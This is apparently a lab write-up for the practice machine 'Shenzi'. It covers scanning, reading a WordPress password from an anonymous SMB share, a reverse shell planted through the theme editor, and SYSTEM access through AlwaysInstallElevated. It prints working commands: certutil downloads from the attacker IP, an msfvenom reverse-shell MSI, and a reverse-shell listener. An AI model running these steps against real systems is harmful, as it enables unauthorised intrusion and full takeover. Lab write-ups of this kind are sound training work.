## Initial Foothold

Port scan `192.168.234.55`
```
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           FileZilla ftpd 0.9.41 beta
| ftp-syst: 
|_  SYST: UNIX emulated by FileZilla
80/tcp    open  http          Apache httpd 2.4.43 ((Win64) OpenSSL/1.1.1g PHP/7.4.6)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-favicon: Unknown favicon MD5: 6EB4A43CB64C97F76562AF703893C8FD
|_http-title: Did not follow redirect to http://192.168.234.55/dashboard/
|_http-server-header: Apache/2.4.43 (Win64) OpenSSL/1.1.1g PHP/7.4.6
135/tcp   open  msrpc?
139/tcp   open  netbios-ssn?
443/tcp   open  ssl/https     Apache/2.4.43 (Win64) OpenSSL/1.1.1g PHP/7.4.6
| ssl-cert: Subject: commonName=localhost
| Issuer: commonName=localhost
| Public Key type: rsa
| Public Key bits: 1024
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2009-11-10T23:48:47
| Not valid after:  2019-11-08T23:48:47
| MD5:     a0a4 4cc9 9e84 b26f 9e63 9f9e d229 dee0
| SHA-1:   b023 8c54 7a90 5bfa 119c 4e8b acca eacf 3649 1ff6
|_SHA-256: 0169 7338 0c0f 1df0 0bd9 593e d8d5 efa3 706c d6df 7993 f614 1272 b805 22ac dd23
|_http-server-header: Apache/2.4.43 (Win64) OpenSSL/1.1.1g PHP/7.4.6
|_http-favicon: Unknown favicon MD5: 6EB4A43CB64C97F76562AF703893C8FD
|_ssl-date: TLS randomness does not represent time
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to https://192.168.234.55/dashboard/
| tls-alpn: 
|_  http/1.1
445/tcp   open  microsoft-ds?
3306/tcp  open  mysql         MariaDB 10.3.24 or later (unauthorized)
5040/tcp  open  unknown
7680/tcp  open  pando-pub?
49664/tcp open  unknown
49665/tcp open  unknown
49666/tcp open  unknown
49667/tcp open  unknown
49668/tcp open  unknown
49669/tcp open  unknown
```
Ports
- 21 (ftp) - anonymous login requires password
- 139, 445 (smb) - failed to enumerate
```
┌──(kali㉿kali)-[~/offsec/shenzi]
└─$ smbclient -L //192.168.234.55/ -N                          

        Sharename       Type      Comment
        ---------       ----      -------
        IPC$            IPC       Remote IPC
        Shenzi          Disk      
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 192.168.234.55 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)

┌──(kali㉿kali)-[~/offsec/shenzi]
└─$ enum4linux  192.168.234.55 -A -Gm -R -t 15
```
- 3306 (mysql) - failed to login
```
┌──(kali㉿kali)-[~/offsec/shenzi]
└─$ mysql -u root -p -h 192.168.234.55 --skip-ssl
Enter password: 
ERROR 1130 (HY000): Host '192.168.45.235' is not allowed to connect to this MariaDB server
```
- 80, 443 (Web) - they are like clones of each other. Nothing interesting that we could find besides phpinfo page. Phpmyadmin is disabled.

Apparently the smbclient is a hit if it list shares. Didn't matter if I got an error message.
```
┌──(kali㉿kali)-[~/offsec/shenzi]
└─$ smbclient  //192.168.234.55/shenzi -N                                                                                  
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Thu May 28 11:45:09 2020
  ..                                  D        0  Thu May 28 11:45:09 2020
  passwords.txt                       A      894  Thu May 28 11:45:09 2020
  readme_en.txt                       A     7367  Thu May 28 11:45:09 2020
  sess_klk75u2q4rpgfjs3785h6hpipp      A     3879  Thu May 28 11:45:09 2020
  why.tmp                             A      213  Thu May 28 11:45:09 2020
  xampp-control.ini                   A      178  Thu May 28 11:45:09 2020

                12941823 blocks of size 4096. 6487779 blocks available
smb: \> mget *
Get file passwords.txt? yes
getting file \passwords.txt of size 894 as passwords.txt (7.0 KiloBytes/sec) (average 7.0 KiloBytes/sec)
Get file readme_en.txt? y
getting file \readme_en.txt of size 7367 as readme_en.txt (53.7 KiloBytes/sec) (average 31.3 KiloBytes/sec)
Get file sess_klk75u2q4rpgfjs3785h6hpipp? y
getting file \sess_klk75u2q4rpgfjs3785h6hpipp of size 3879 as sess_klk75u2q4rpgfjs3785h6hpipp (34.8 KiloBytes/sec) (average 32.3 KiloBytes/sec)
Get file why.tmp? y
getting file \why.tmp of size 213 as why.tmp (1.7 KiloBytes/sec) (average 24.5 KiloBytes/sec)
Get file xampp-control.ini? y
getting file \xampp-control.ini of size 178 as xampp-control.ini (1.5 KiloBytes/sec) (average 20.1 KiloBytes/sec)
```

In password.txt, we get this. The wordpress password seems unique.
```
### XAMPP Default Passwords ###

1) MySQL (phpMyAdmin):

   User: root
   Password:
   (means no password!)

2) FileZilla FTP:

   [ You have to create a new user on the FileZilla Interface ] 

3) Mercury (not in the USB & lite version): 

   Postmaster: Postmaster (postmaster@localhost)
   Administrator: Admin (admin@localhost)

   User: newuser  
   Password: wampp 

4) WEBDAV: 

   User: xampp-dav-unsecure
   Password: ppmax2011
   Attention: WEBDAV is not active since XAMPP Version 1.7.4.
   For activation please comment out the httpd-dav.conf and
   following modules in the httpd.conf
   
   LoadModule dav_module modules/mod_dav.so
   LoadModule dav_fs_module modules/mod_dav_fs.so  
   
   Please do not forget to refresh the WEBDAV authentification (users and passwords).     

5) WordPress:

   User: admin
   Password: FeltHeadwallWight357
```

Although gobuster did not find any directories, we have to theorize. I cheated and the answer is shenzi.
```
┌──(kali㉿kali)-[~/offsec/shenzi]
└─$ gobuster dir -u https://192.168.234.55/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt  -k -t 30

===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     https://192.168.234.55/
[+] Method:                  GET
[+] Threads:                 30
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
img                  (Status: 301) [Size: 340] [--> https://192.168.234.55/img/]
webalizer            (Status: 403) [Size: 1040]
phpmyadmin           (Status: 403) [Size: 1199]
dashboard            (Status: 301) [Size: 346] [--> https://192.168.234.55/dashboard/]
IMG                  (Status: 301) [Size: 340] [--> https://192.168.234.55/IMG/]
Img                  (Status: 301) [Size: 340] [--> https://192.168.234.55/Img/]
examples             (Status: 503) [Size: 1054]
xampp                (Status: 301) [Size: 342] [--> https://192.168.234.55/xampp/]
licenses             (Status: 403) [Size: 1199]
server-status        (Status: 403) [Size: 1199]
Dashboard            (Status: 301) [Size: 346] [--> https://192.168.234.55/Dashboard/]
con                  (Status: 403) [Size: 1040]
Webalizer            (Status: 301) [Size: 346] [--> https://192.168.234.55/Webalizer/]
aux                  (Status: 403) [Size: 1040]
WEBALIZER            (Status: 301) [Size: 346] [--> https://192.168.234.55/WEBALIZER/]
prn                  (Status: 403) [Size: 1040]
server-info          (Status: 403) [Size: 1199]
Con                  (Status: 403) [Size: 1040]
Progress: 62281 / 62281 (100.00%)
===============================================================
Finished
===============================================================
```

login at http://192.168.234.55/shenzi/wp-login.php with `admin:FeltHeadwallWight357`

Under theme editor, edit the 404.php template
http://192.168.234.55/shenzi/wp-admin/theme-editor.php?file=404.php&theme=twentytwenty

We used the ivan reverse php as that is more suitable for windows. Then we ran feroxbuster to trigger the error pages.
```
┌──(kali㉿kali)-[~/offsec/shenzi]
└─$ feroxbuster -u http://192.168.234.55/shenzi -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt -x "txt,html,php,jsp,asp,aspx,zip,odt" -k 

┌──(kali㉿kali)-[~/offsec/shenzi]
└─$ penelope -p 445    
[+] Listening for reverse shells on 0.0.0.0:445 -> 127.0.0.1 • 10.0.2.130 • 172.17.0.1 • 172.18.0.1 • 192.168.45.235
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => SHENZI 192.168.234.55 Microsoft_Windows_10_Pro-x64-based_PC 👤 shenzi\shenzi 😍️ Session ID <1>
[+] Added readline support...
[+] Interacting with session [1] • Readline • Menu key Ctrl-D ⇐
[+] Session log: /home/kali/.penelope/sessions/SHENZI~192.168.234.55-Microsoft_Windows_10_Pro-x64-based_PC/2026_12_14-10_50_56-290-shenzi\shenzi.log
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
[+] [New Reverse Shell] => SHENZI 192.168.234.55 Microsoft_Windows_10_Pro-x64-based_PC 👤 shenzi\shenzi 😍️ Session ID <2>
[+] [New Reverse Shell] => SHENZI 192.168.234.55 Microsoft_Windows_10_Pro-x64-based_PC 👤 shenzi\shenzi 😍️ Session ID <3>
[+] [New Reverse Shell] => SHENZI 192.168.234.55 Microsoft_Windows_10_Pro-x64-based_PC 👤 shenzi\shenzi 😍️ Session ID <4>
[+] [New Reverse Shell] => SHENZI 192.168.234.55 Microsoft_Windows_10_Pro-x64-based_PC 👤 shenzi\shenzi 😍️ Session ID <5>
[+] [New Reverse Shell] => SHENZI 192.168.234.55 Microsoft_Windows_10_Pro-x64-based_PC 👤 shenzi\shenzi 😍️ Session ID <6>
[+] [New Reverse Shell] => SHENZI 192.168.234.55 Microsoft_Windows_10_Pro-x64-based_PC 👤 shenzi\shenzi 😍️ Session ID <7>
[+] [New Reverse Shell] => SHENZI 192.168.234.55 Microsoft_Windows_10_Pro-x64-based_PC 👤 shenzi\shenzi 😍️ Session ID <8>
whoami
shenzi\shenzi
```

### Alternative
```
# You can see the sytax here if you have ever Bruteforced a WordPress site.  
# Knowing this structure is worthwhile. It will come up again.  
# http://$IP/WP-Root-Install/themes/theme-year-name/404.php  
  
http://192.168.234.55/shenzi/themes/twentytwenty/404.php
```
## Privesc

```
PS C:\Users\shenzi\desktop> whoami /all

USER INFORMATION
----------------

User Name     SID                                           
============= ==============================================
shenzi\shenzi S-1-5-21-2141929748-2461147466-4258878046-1002


GROUP INFORMATION
-----------------

Group Name                             Type             SID          Attributes                                        
====================================== ================ ============ ==================================================
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\INTERACTIVE               Well-known group S-1-5-4      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                          Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
LOCAL                                  Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192                                                    


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State   
============================= ==================================== ========
SeShutdownPrivilege           Shut down the system                 Disabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled 
SeUndockPrivilege             Remove computer from docking station Disabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Disabled
SeTimeZonePrivilege           Change the time zone                 Disabled
```

Run winpeas.exe
```
PS C:\Windows\Temp> certutil -urlcache -f http://192.168.45.235/winPEASx64.exe winpeas.exe
e -f http://192.168.45.235/winPEASx64.exe winpeas.exe
```

Saw something suspicious on winpeas.
```
����������͹ Checking AlwaysInstallElevated (T1548.002)
�  https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html#alwaysinstallelevated
    AlwaysInstallElevated set to 1 in HKLM!
    AlwaysInstallElevated set to 1 in HKCU!
```

This means that **any** MSI you install runs as **SYSTEM**. This is one of the most reliable Windows privescs. You just need to craft a malicious MSI

```
┌──(kali㉿kali)-[~/offsec/shenzi]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.235 LPORT=443 -f msi -o evil.msi
┌──(kali㉿kali)-[~/offsec/shenzi]
└─$ python3 -m http.server 80
```

```
PS C:\Users\shenzi\desktop> certutil -urlcache -f http://192.168.45.235/evil.msi evil.msi
ttp://192.168.45.235/evil.msi evil.msi
****  Online  ****
CertUtil: -URLCache command completed successfully.
PS C:\Users\shenzi\desktop> ./evil.msi
```

We caught a nt authority shell at port 443.